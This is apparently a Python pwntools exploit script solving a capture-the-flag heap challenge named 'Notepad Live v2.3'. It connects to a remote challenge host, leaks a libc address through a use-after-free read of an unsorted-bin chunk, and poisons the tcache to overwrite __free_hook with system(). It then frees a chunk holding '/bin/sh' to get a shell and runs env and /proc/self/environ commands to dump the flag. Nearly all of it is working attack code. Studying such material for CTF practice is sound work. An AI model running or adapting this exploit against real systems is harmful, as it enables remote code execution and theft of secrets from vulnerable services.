#!/usr/bin/env python3
# Notepad Live v2.3 - UAF (glibc 2.31, no safe-linking, __free_hook present)
# Flag lives in the service environment -> pop a shell, run `env`.
from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

# libc = decode option 6 the same way you did the binary (strip the
# -----BEGIN/END BASE64----- lines, then `base64 -d`). Verified version:
#   Debian GLIBC 2.31-13+deb11u14
libc = ELF('./libc.so.6')
# elf  = ELF('./chall')   # not needed: no PIE leak used

HOST, PORT = 'l-1289c25dab4b403d-8080.c3a73070.tb7.in', 443
def conn():
    return remote(HOST, PORT, ssl=True)     # local test: process('./chall')
io = conn()

# ---- menu wrappers (prompts confirmed from disasm) ----
MENU = b'7) leave\n> '
def menu(c):            io.sendlineafter(MENU, str(c).encode())
def create(data):       menu(1); io.sendafter(b'content> ', data)       # fills first free slot
def edit(i, data):      menu(2); io.sendlineafter(b'idx> ', str(i).encode()); io.sendafter(b'data> ', data)
def delete(i):          menu(3); io.sendlineafter(b'idx> ', str(i).encode())
def view(i):
    menu(4); io.sendlineafter(b'idx> ', str(i).encode())
    buf = io.recv(0x20)                      # view_note writes exactly 32 raw bytes
    io.recvuntil(b'[end]')
    return buf

# ---- 1) libc leak via unsorted bin ----
for _ in range(9):        # notes 0..8 (idx 8 is a guard, keeps 7 off the top)
    create(b'A' * 0x88)
for i in range(8):        # free 0..7: 0..6 fill tcache(7), 7 -> unsorted
    delete(i)

leak = u64(view(7)[:8])                       # unsorted fd = &main_arena + 0x60
log.success(f'leak        = {hex(leak)}')
off_mh = libc.symbols['__malloc_hook']        # file offset (libc.address still 0)
libc.address = leak - 0x60 - 0x10 - off_mh    # main_arena = __malloc_hook + 0x10
log.success(f'libc base   = {hex(libc.address)}')
assert libc.address & 0xfff == 0, 'libc base not page-aligned -> leak math/libc wrong'
system    = libc.sym['system']
free_hook = libc.sym['__free_hook']
log.info(f'system={hex(system)}  __free_hook={hex(free_hook)}')

# ---- 2) tcache poison __free_hook = system ----
# tcache head is note 6 (last of the 7 freed). Point its fd at __free_hook.
edit(6, p64(free_hook))                        # UAF write: 6.fd -> __free_hook
edit(8, b'/bin/sh\x00')                         # stash the command in a live chunk
create(b'B' * 0x10)                             # pops note 6 ; head now = __free_hook
create(p64(system))                             # pops __free_hook, read() writes system there

# ---- 3) trigger: free('/bin/sh') -> system('/bin/sh') ----
delete(8)

log.success('shell (hopefully) - dumping env')
io.sendline(b'env; cat /proc/self/environ | tr "\\0" "\\n" | grep -a ctf7; echo "=== also try ==="; env | grep -ai flag')
io.interactive()                                # look for ctf7{...}
